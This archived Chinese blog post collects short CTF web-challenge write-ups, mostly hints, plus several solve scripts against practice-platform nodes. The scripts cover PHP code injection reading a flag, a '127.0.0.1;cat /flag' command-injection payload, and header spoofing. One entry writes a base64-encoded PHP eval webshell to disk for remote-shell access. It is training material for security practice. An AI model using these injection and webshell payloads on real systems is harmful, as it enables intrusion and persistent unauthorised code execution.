---
title: Web入门-入门泛做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-%E5%85%A5%E9%97%A8%E6%B3%9B%E5%81%9A%E9%A2%98
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Web
summary: Web入门-入门泛做题[LitCTF 2023]我Flag呢？略。 [LitCTF 2023]PHP是世界上最好的语言！！123456789101112from selenium import webdriverimport
  timebrowser=webdriver.Edge()browser.get('http:/...
license: 版权归原作者所有
content_hash: sha256:3627de605ab89a3821c54858372f0228d5450e9c360957d24b60ee1a71628ae5
---

> **原文标题**：Web入门-入门泛做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-%E5%85%A5%E9%97%A8%E6%B3%9B%E5%81%9A%E9%A2%98>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### [LitCTF 2023]我Flag呢？

略。

### [LitCTF 2023]PHP是世界上最好的语言！！

```python
from selenium import webdriver
import time
browser=webdriver.Edge()
browser.get('http://node5.anna.nssctf.cn:28327/')
elem1=browser.find_element_by_id('php_code');
elem1.send_keys("<?phpsystem(\"cat ../../../flag\");?>")
elem2=browser.find_element_by_id('run');
elem2.click()
time.sleep(1)
elem3=browser.find_element_by_id('run_result');
print(elem3.text[-44:]);
browser.quit()
```

### [NCTF 2018]签到题

抓包用重放器。

### [LitCTF 2023]导弹迷踪

略。

### [NSSCTF 2022 Spring Recruit]ezgame

略。

### [LitCTF 2023]Follow me and hack me

```python
import requests
payload1={'Challenge':'i\'m_c0m1ng'}
response1=requests.post('http://node5.anna.nssctf.cn:28170/?CTF=Lit2023',data=payload1)
print(response1.text[-203:-159])
```

### [LitCTF 2023]Ping

```python
import requests
payload1={'command':'127.0.0.1;cat /flag','ping':'Ping'}
response1=requests.post('http://node5.anna.nssctf.cn:28310/',data=payload1)
print(response1.text[-85:-41])
```

### [LitCTF 2023]作业管理系统

略。

### [UUCTF 2022 新生赛]websign

在url前加上view-source:查看源代码。

### [HDCTF 2023]Welcome To HDCTF 2023

？？？我就等了一会就赢了，拿flag？？？

### [LitCTF 2023]Http pro max plus

第一层XFF，尝试X-Forwarded-For发现被嘲讽，正确为Client-IP。

第二层Referer，第三层代理Via，第四层改User-Agent，访问/wtfwtfwtfwtf.php和sejishikong.php。

### [NISACTF 2022]checkin

一看高亮不对劲，复制到010Editor中看，把真正的参数名和值找到：

```
http://node5.anna.nssctf.cn:28317/?ahahahaha=jitanglailo&%E2%80%AE%E2%81%A6%55%67%65%69%77%6F%E2%81%A9%E2%81%A6%63%75%69%73%68%69%79%75%61%6E=%E2%80%AE%E2%81%A6%20%46%6C%61%67%21%E2%81%A9%E2%81%A6%4E%31%53%41%43%54%46
```

### [GDOUCTF 2023]EZ WEB

看源码提示路由/src，访问得到Python源码，找到/super-secret-route-nobody-will-guess路由，触发方式为PUT。

可以尝试Netcat，也可以Burpsuit抓包改HTTP头为PUT。

```bash
nc node5.anna.nssctf.cn 28535
```

内容：

```
PUT /super-secret-route-nobody-will-guess HTTP/1.1
```

### [LitCTF 2023]Vim yyds

Vim强制退出会留下.index.php.swp文件，用Vim进行恢复：

```bash
vim -r .index.php.swp
```

POST传参：

```
password=R2l2ZV9NZV9Zb3VyX0ZsYWc=&cmd=echo "PD9waHAgZXZhbCgkX1BPU1RbY2NdKTs/Pg==" | base64 -d >cc.php
```

写入木马cc.php，密码cc，蚁剑连接。

### [HNCTF 2022 Week1]2048

略。

### [SWPUCTF 2022 新生赛]ez_ez_php(revenge)

略。

### [HNCTF 2022 Week1]easy_html

烂题。

### [羊城杯 2020]easycon

<https://tool.jisuapi.com/base642pic.html>

### [HNCTF 2022 Week1]What is Web

略。

### [HNCTF 2022 Week1]easy_upload

略。

### [HNCTF 2022 Week1]Interesting_http

略。

### [SWPUCTF 2022 新生赛]where_am_i

抽象题别做。

### [SWPUCTF 2022 新生赛]xff

略。

### [SWPUCTF 2022 新生赛]js_sign

tapcode。

### [MoeCTF 2021]2048

略。

### [FSCTF 2023]webshell是啥捏

抽象。

### [FSCTF 2023]源码！启动!

略。
